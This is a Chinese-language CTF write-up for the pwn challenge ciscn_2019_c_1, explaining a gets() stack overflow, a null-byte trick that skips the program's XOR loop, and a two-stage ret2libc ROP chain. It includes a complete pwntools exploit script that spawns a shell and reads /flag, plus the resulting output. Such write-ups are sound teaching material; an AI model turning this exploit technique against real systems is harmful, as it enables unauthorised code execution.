---
title: ciscn_2019_c_1 题解
tags:
  - CTF
  - 平台：CTF2
  - 题解
  - pwn
  - 栈溢出
  - ret2libc
  - 格式化字符串
categories:
  - - CTF题解
    - Pwn
date: 2026-12-07 10:40:00
---


# ciscn_2019_c_1 题解

## 0x00 题目元数据

| 项目 | 信息 |
| --- | --- |
| 来源 | CISCN 2019 初赛（c_1） |
| Arch | `amd64-64-little` |
| RELRO | `Partial RELRO` |
| Stack（Canary） | `No canary found` |
| NX | `NX enabled` |
| PIE | `No PIE (0x400000)` |
| Stripped | `No` |
| libc | 2.27-3ubuntu1（Ubuntu 18） |
| 远端 | `e9385cb0b47b8bd1920321fa.tcp-ctf2.dasctf.com:9999`（TLS，SNI=host） |

## 0x01 漏洞点

菜单选 `1.Encrypt` 进入 `encrypt()`：

```c
int encrypt()
{
  char s[80]; // [rsp+0h] [rbp-50h] BYREF

  memset(s, 0, 50);
  puts("Input your Plaintext to be encrypted");
  gets(s);                       // 无长度限制
  ...
}
```

`s` 到返回地址的偏移为 **0x58**（`0x50` 缓冲区 + 8 字节 saved rbp），可以覆盖返回地址。

`gets` 之后还有一段逐字节处理，会破坏 payload：

```c
if (s[x] <= 96 || s[x] > 122)          // 非小写字母
  if (s[x] <= 64 || s[x] > 90)         // 非大写字母
    if (s[x] > 47 && s[x] <= 57) s[x] ^= 0x0F;   // 数字
  else s[x] ^= 0x0E;                   // 大写字母
else s[x] ^= 0x0D;                     // 小写字母
```

循环条件是 `x < strlen(s)`。**payload 第一个字节写 `\x00`，`strlen(s)` 直接返回 0**，循环一次都不执行，后面的地址和填充原样留在栈上。这是绕开这段"加密"的关键。

## 0x02 利用思路

1. 第一次溢出：`pop rdi; ret` → `puts@got` → `puts@plt` → `main`，泄露 libc 后回到菜单重新来一轮。
2. 用泄露值减去 `puts` 偏移得到 libc 基址。本题远程的 `puts` 低 12 位是 `0x9c0`，对应 Ubuntu 18.04 的 **2.27-3ubuntu1**（`puts` 偏移 `0x809c0`）。
3. 第二次溢出：`ret` → `pop rdi` → `/bin/sh` → `system`。多垫一个 `ret` 是为了让 `system` 入口处的栈 16 字节对齐（Ubuntu 18.04 的 `system` 对齐敏感，不加会在 `do_system` 里崩）。

只要每次发送都以 `\x00` 开头，两轮都不会被 `encrypt()` 改写。

## 0x03 EXP

```python
#!/usr/bin/env python3
from pwn import *

context(arch='amd64', os='linux', log_level='info')
e = ELF('./pwn')
libc = ELF('./libc.so.6')          # 2.27-3ubuntu1

io = remote('e9385cb0b47b8bd1920321fa.tcp-ctf2.dasctf.com', 9999,
            ssl=True, sni='e9385cb0b47b8bd1920321fa.tcp-ctf2.dasctf.com')

POP_RDI = 0x400c83
RET = 0x4006b9


def encrypt(payload):
    io.sendlineafter(b'Input your choice!', b'1')
    io.sendlineafter(b'Input your Plaintext to be encrypted', payload)


# ---------- 第一轮：泄露 puts，回 main ----------
encrypt(b'\x00' + b'A' * 0x57 + p64(POP_RDI) + p64(e.got['puts'])
        + p64(e.plt['puts']) + p64(e.symbols['main']))

io.recvuntil(b'Ciphertext\n\n')          # puts(s) 以 \x00 开头，只输出一个空行
puts_leak = u64(io.recvline().strip().ljust(8, b'\x00'))
libc_base = puts_leak - libc.symbols['puts']

# ---------- 第二轮：system("/bin/sh") ----------
binsh = libc_base + next(libc.search(b'/bin/sh'))
system = libc_base + libc.symbols['system']

encrypt(b'\x00' + b'A' * 0x57 + p64(RET) + p64(POP_RDI) + p64(binsh) + p64(system))
io.recvuntil(b'Ciphertext\n')

io.sendline(b'id; cat /flag')
print(io.recvall(timeout=5).decode('latin-1', 'ignore'))
```

## 0x04 结果

```
uid=1000(ctf) gid=1000(ctf) groups=1000(ctf)
CTF2{70cf90e2-4e5a-4dd3-948e-b1288ecb27e5}
```

## 0x05 小结

两点坑：

- `encrypt()` 里的异或循环会把地址字节改坏，必须让 `strlen(s) == 0` 才拿得到干净的栈布局。首字节 `\x00` 是最省事的办法，不需要手工逆运算每个字节。
- 第二次 ROP 多垫一个 `ret`。Ubuntu 18.04 的 `system` 对栈对齐要求很严，少了这个 `ret` 会死在 `do_system` 的 `movaps` 上。
